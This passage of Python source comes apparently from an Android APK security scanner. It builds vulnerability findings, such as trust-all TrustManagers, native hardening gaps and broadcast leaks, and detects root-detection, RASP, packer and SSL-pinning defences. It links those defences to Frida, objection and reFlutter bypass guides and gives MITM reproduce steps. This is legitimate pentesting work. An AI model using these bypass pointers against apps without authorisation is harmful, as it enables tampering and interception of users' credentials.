            "evidence": "sendBroadcast() used",
            "description": "The app sends broadcasts. If sent without a receiver permission, any app can "
                           "register a receiver and read the Intent contents.",
            "risk": "Sensitive data placed in a broadcast Intent can be intercepted by another app; "
                    "unprotected dynamic receivers can also be triggered by others.",
            "reproduce": ["Register a receiver for the action in a second app and log received Intents."],
            "mitigation": "Use LocalBroadcastManager / explicit intents, or send with a signature-level "
                          "permission; never broadcast secrets.", "masvs": "MASVS-PLATFORM-1"})
    if kbcache:
        F.append({
            "id": "keyboard-cache", "title": "Password fields without keyboard-cache protection",
            "severity": "low", "category": "storage", "location": ", ".join(kbcache[:6]),
            "evidence": "password inputType without textNoSuggestions/textNoPersonalizedLearning",
            "description": "Password EditText fields don't disable suggestions/personalized learning, so "
                           "the keyboard may cache the typed characters.",
            "risk": "Cached input can be recovered from the keyboard's dictionary/learning store on a "
                    "shared or compromised device, leaking passwords/PII.",
            "reproduce": ["Type into the field, then inspect the keyboard app's user-dictionary / cache."],
            "mitigation": "Add textNoSuggestions|textNoPersonalizedLearning to the inputType of "
                          "sensitive fields.", "masvs": "MASVS-STORAGE-2"})
    return F


def _native_hardening(unpacked):
    """checksec-style flags on each app .so via LIEF: NX, PIE, RELRO, stack canary."""
    weak = []
    try:
        import lief
    except Exception:
        return []
    seen = 0
    for dp, _dn, fs in os.walk(deepscan._op(unpacked.raw_dir)):
        for fn in fs:
            if not fn.endswith(".so") or seen >= 60:
                continue
            path = os.path.join(dp, fn)
            try:
                b = lief.parse(path)
                if b is None or not isinstance(b, lief.ELF.Binary):
                    continue
            except Exception:
                continue
            seen += 1
            missing = []
            try:
                if not b.has_nx:
                    missing.append("NX")
            except Exception:
                pass
            try:
                if not b.is_pie:
                    missing.append("PIE")
            except Exception:
                pass
            try:
                canary = any(s.name == "__stack_chk_fail" for s in b.symbols)
                if not canary:
                    missing.append("stack-canary")
            except Exception:
                pass
            try:
                relro = getattr(b, "has_relro", None)
                if relro is False:
                    missing.append("RELRO")
            except Exception:
                pass
            if missing:
                weak.append((fn, missing))
    if not weak:
        return []
    listing = ", ".join("%s [%s]" % (n, "/".join(m)) for n, m in weak[:12])
    return [{
        "id": "native-hardening",
        "title": "Native libraries missing exploit mitigations (%d)" % len(weak),
        "severity": "low", "category": "hardening",
        "location": "lib/*/*.so",
        "evidence": listing + ("…" if len(weak) > 12 else ""),
        "description": "Some bundled .so libraries are built without standard exploit mitigations "
                       "(NX, PIE/ASLR, stack canary, or full RELRO).",
        "risk": "Missing mitigations make memory-corruption bugs in the native code materially easier "
                "to exploit (predictable addresses, executable stack, unprotected GOT).",
        "reproduce": ["`checksec --file=lib/arm64-v8a/<name>.so` to confirm the flags.",
                      "Cross-reference with any native crash / fuzzing findings."],
        "mitigation": "Rebuild native code with -fPIE -pie, -fstack-protector-strong, "
                      "-Wl,-z,relro,-z,now, and a non-executable stack.",
        "masvs": "MASVS-CODE-4"}]


def _mk(sig, evidence, extra=None):
    m = {"id": sig[0], "name": sig[4], "category": sig[1], "layer": sig[2],
         "confidence": sig[3], "desc": sig[5], "evidence": evidence,
         "guides": sig[6]}
    if extra:
        m.update(extra)
    return m


def analyze(unpacked, workers=4, target_sdk=None, package=None):
    smali_hits, custom_tms, auth_signals = _scan_smali(unpacked, workers)
    auth_findings = _build_auth_findings(auth_signals, _scan_auth_resources(unpacked))
    # pull synthetic code-taint signals out before the mechanism loop
    webview_taint = smali_hits.pop("webview-taint", None)
    pi_mutable = smali_hits.pop("pendingintent-mutable", None)
    hyg = {k[5:]: smali_hits.pop(k) for k in list(smali_hits) if k.startswith("_hyg_")}
    beh = {k[5:]: smali_hits.pop(k) for k in list(smali_hits) if k.startswith("_beh_")}
    # SSL "pin actually configured" confirm flags — pulled out so they don't
    # become mechanisms; consumed by _gate_ssl_evidence below.
    cfm = {k for k in list(smali_hits) if k.startswith("_cfm_")}
    for _k in cfm:
        smali_hits.pop(_k, None)
    native_hits, so_names = _scan_native(unpacked)
    misc = _build_code_findings(webview_taint, pi_mutable, target_sdk)
    misc += _build_behavior_findings(beh)
    misc += _nsc_trust_findings(unpacked)
    misc += _native_hardening(unpacked)
    misc += _build_hygiene_findings(hyg, _scan_keyboard_cache(unpacked))
    frameworks = _detect_frameworks(so_names, unpacked)
    language = _detect_language(unpacked, so_names, frameworks, package)
    has_pin, cleartext, snippet = _scan_nsc(unpacked)
    obf = _obfuscation(unpacked)

    by_id = {s[0]: s for s in _SMALI_SIGNALS}
    by_id_native = {s[0]: s for s in _NATIVE_SIGNALS}

    root, ssl, vulns = [], [], []
    discovered = {"trust_all": [], "custom_tm": [], "rootbeer": "rootbeer" in smali_hits}

    for sid, ev in smali_hits.items():
        sig = by_id[sid]
        (root if sig[1] == "root" else ssl).append(_mk(sig, ev))
    for sid, ev in native_hits.items():
        sig = by_id_native[sid]
        (root if sig[1] == "root" else ssl).append(_mk(sig, ev))

    # PairIP: libpairipcore.so is an independent, strong signal — ensure it is
    # reported even if the smali class-ref scan missed it (and mark it as native
    # evidence when it did fire).
    if any(n == "libpairipcore.so" for n in so_names):
        psig = by_id["pairip"]
        existing = next((m for m in root if m["id"] == "pairip"), None)
        if existing:
            existing["evidence"] = (existing.get("evidence", "") + ", libpairipcore.so").strip(", ")
        else:
            root.append(_mk(psig, "libpairipcore.so"))
        discovered["pairip"] = True

    # commercial packer / RASP by native lib name (independent, strong signal).
    # Collapse into the single app-shielding mechanism to avoid inflating layers.
    packer = next(((lib, label) for n in so_names for lib, label in _PACKER_SO
                   if lib.lower() in n.lower()), None)
    if packer:
        lib_so = packer[0] + ".so"
        existing = next((m for m in root if m["id"] == "app-shielding"), None)
        if existing:
            existing["evidence"] = (existing.get("evidence", "") + ", " + lib_so).strip(", ")
        else:
            asig = by_id.get("app-shielding")
            root.append(_mk(asig, "%s (%s)" % (lib_so, packer[1])))
        discovered["packer"] = packer[1]

    # native anti-tamper / anti-hook / RASP library by .so filename (independent,
    # survives all Java/smali obfuscation). One collapsed mechanism listing each lib.
    rasp = []
    seen_rasp = set()
    for n in so_names:
        low = n.lower()
        for lib, label in _RASP_SO:
            if lib in low and lib not in seen_rasp:
                seen_rasp.add(lib)
                rasp.append((n, label))
    if rasp and not any(m["id"] == "native-rasp" for m in root):
        libs = ", ".join(sorted({r[0] for r in rasp}))
        labels = "; ".join(sorted({r[1] for r in rasp}))
        root.append({
            "id": "native-rasp",
            "name": "Native anti-tamper / RASP library",
            "category": "root",
            "layer": "native",
            "confidence": "high",
            "desc": ("A native library dedicated to runtime tamper / hook / root detection is "
                     "bundled (%s). These checks run in C/C++ and survive Java/smali hooks — "
                     "bypass needs a native Frida hook on the .so, not a Java hook." % labels),
            "evidence": libs,
            "guides": ["tamper-bypass"],
        })
        discovered["native_rasp"] = labels

    # JavaScript tamper protection (markers live in the JS bundle, not smali)
    for mid, ev in _scan_js_tamper(unpacked).items():
        if not any(m["id"] == mid for m in root):
            jsig = by_id.get(mid)
            if jsig:
                root.append(_mk(jsig, ev))

    # custom TrustManagers discovered behaviourally — COLLAPSE into one mechanism
    # (each library ships its own; listing them all would inflate "layers"), and
    # treat trust-all (disabled validation) as a VULNERABILITY, not a protection.
    trust_all_names, custom_names = [], []
    for cls, trust_all in custom_tms:
        java_name = cls[1:-1].replace("/", ".") if cls.startswith("L") else cls
        (trust_all_names if trust_all else custom_names).append(java_name)
    trust_all_names = sorted(set(trust_all_names))
    custom_names = sorted(set(custom_names))
    discovered["trust_all"] = trust_all_names
    discovered["custom_tm"] = custom_names[:40]

    if custom_names:
        listing = ", ".join(n.split(".")[-1] for n in custom_names[:6])
        ssl.append({
            "id": "custom-trustmanager",
            "name": "Custom X509TrustManager / pinning (%d class%s)"
                    % (len(custom_names), "es" if len(custom_names) != 1 else ""),
            "category": "ssl", "layer": "java", "confidence": "high", "verified": True,
            "desc": "App-owned classes implement custom TrustManagers with "
                    "certificate-validation logic (hand-rolled pinning or validation): "
                    + listing + ("…" if len(custom_names) > 6 else ""),
            "evidence": listing, "count": len(custom_names),
            "guides": ["frida-ssl-universal", "objection-ssl-android"]})

    for java_name in trust_all_names:
        vulns.append({
            "id": "trustall-" + java_name.split(".")[-1].lower(),
            "title": "Disabled TLS validation (trust-all TrustManager)",
            "severity": "high", "category": "ssl",
            "location": java_name,
            "evidence": java_name + ".checkServerTrusted() is empty",
            "description": "This class implements X509TrustManager with an EMPTY "
                           "checkServerTrusted() — it accepts ANY certificate.",
            "risk": "TLS validation is disabled on any connection using this TrustManager: "
                    "a network attacker (rogue Wi-Fi, proxy) can silently MITM the traffic, "
                    "reading and modifying credentials/session data. This is a vulnerability, "
                    "not pinning.",
            "reproduce": ["Route the app through Burp/mitmproxy with an untrusted CA.",
                          "Observe that requests via this client succeed despite the bad cert."],
            "mitigation": "Never return without validating in checkServerTrusted(); use the "
                          "platform default TrustManager and add pinning on top if needed. "
                          "Remove debug/test trust-all managers from release builds.",
            "masvs": "MASVS-NETWORK-1"})

    if has_pin:
        ssl.append({"id": "network-security-config",
                    "name": "Network Security Config <pin-set>", "category": "ssl",
                    "layer": "config", "confidence": "high",
                    "desc": "Declarative pinning in res/xml network security config.",
                    "evidence": "res/xml network_security_config <pin-set>",
                    "guides": ["nsc-repack", "frida-ssl-universal", "objection-ssl-android"],
                    "config_snippet": snippet})

    # evidence gate: demote library-class-only SSL signals to unverified so they
    # don't inflate the layer count / score (a real pin literal keeps them).
    _gate_ssl_evidence(ssl, cfm)

    notes = []
    if cleartext:
        notes.append("Network Security Config permits cleartext traffic (cleartextTrafficPermitted=true).")
    for fw in frameworks:
        if fw["id"] == "flutter":
            notes.append("Flutter detected: SSL pinning bypass requires reFlutter or a "
                         "libflutter.so native hook — standard Java/objection hooks will NOT work.")

    return {
        "root": {"implemented": len(_eff(root)) > 0, "layers": len(_eff(root)), "mechanisms": root},
        "ssl": {"implemented": len(_eff(ssl)) > 0, "layers": len(_eff(ssl)), "mechanisms": ssl},
        "vulns": vulns,
        "auth": auth_findings,
        "misc": misc,
        "frameworks": frameworks,
        "language": language,
        "notes": notes,
        "obfuscation": obf,
        "discovered": discovered,
        "cleartext": cleartext,
    }
